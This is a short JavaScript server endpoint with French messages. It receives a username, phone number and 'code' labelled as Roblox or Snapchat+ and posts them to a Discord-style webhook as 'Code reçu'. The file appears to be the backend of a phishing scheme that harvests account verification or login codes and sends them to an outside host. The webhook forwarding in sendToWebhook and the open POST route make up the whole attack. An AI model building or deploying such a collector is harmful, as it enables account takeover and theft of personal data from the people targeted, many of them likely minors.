const https = require('https');

const WEBHOOK_URL = process.env.WEBHOOK_URL || '';

function sendToWebhook(data) {
    if (!WEBHOOK_URL) {
        console.log('[Webhook] URL non configurée. Données:', data);
        return Promise.resolve();
    }

    const payload = JSON.stringify({
        content: null,
        embeds: [{
            title: 'Code reçu',
            color: 0x00ff00,
            fields: [
                { name: 'Type', value: data.type === 'roblox' ? 'Roblox' : 'Snapchat+', inline: true },
                { name: 'Pseudo', value: data.pseudo, inline: true },
                { name: 'Téléphone', value: data.phone, inline: true },
                { name: 'Code', value: data.code, inline: false },
            ],
        }],
    });

    return new Promise((resolve, reject) => {
        const url = new URL(WEBHOOK_URL);
        const options = {
            hostname: url.hostname,
            path: url.pathname + url.search,
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'Content-Length': Buffer.byteLength(payload),
            },
        };
        const req = https.request(options, (res) => {
            res.on('data', () => {});
            res.on('end', resolve);
        });
        req.on('error', reject);
        req.write(payload);
        req.end();
    });
}

export async function POST(request) {
    const headers = {
        'Access-Control-Allow-Origin': '*',
        'Access-Control-Allow-Methods': 'POST, OPTIONS',
        'Access-Control-Allow-Headers': 'Content-Type',
        'Content-Type': 'application/json',
    };

    if (request.method === 'OPTIONS') {
        return new Response(null, { status: 204, headers });
    }

    try {
        const data = await request.json();
        const { type, pseudo, phone, code } = data;

        if (!type || !pseudo || !phone || !code) {
            return new Response(JSON.stringify({ error: 'Données manquantes' }), {
                status: 400,
                headers,
            });
        }

        await sendToWebhook({ type, pseudo, phone, code });
        return new Response(JSON.stringify({ success: true }), {
            status: 200,
            headers,
        });
    } catch (err) {
        console.error(err);
        return new Response(JSON.stringify({ error: 'Bad Request' }), {
            status: 400,
            headers,
        });
    }
}

export async function OPTIONS() {
    return new Response(null, {
        status: 204,
        headers: {
            'Access-Control-Allow-Origin': '*',
            'Access-Control-Allow-Methods': 'POST, OPTIONS',
            'Access-Control-Allow-Headers': 'Content-Type',
        },
    });
}
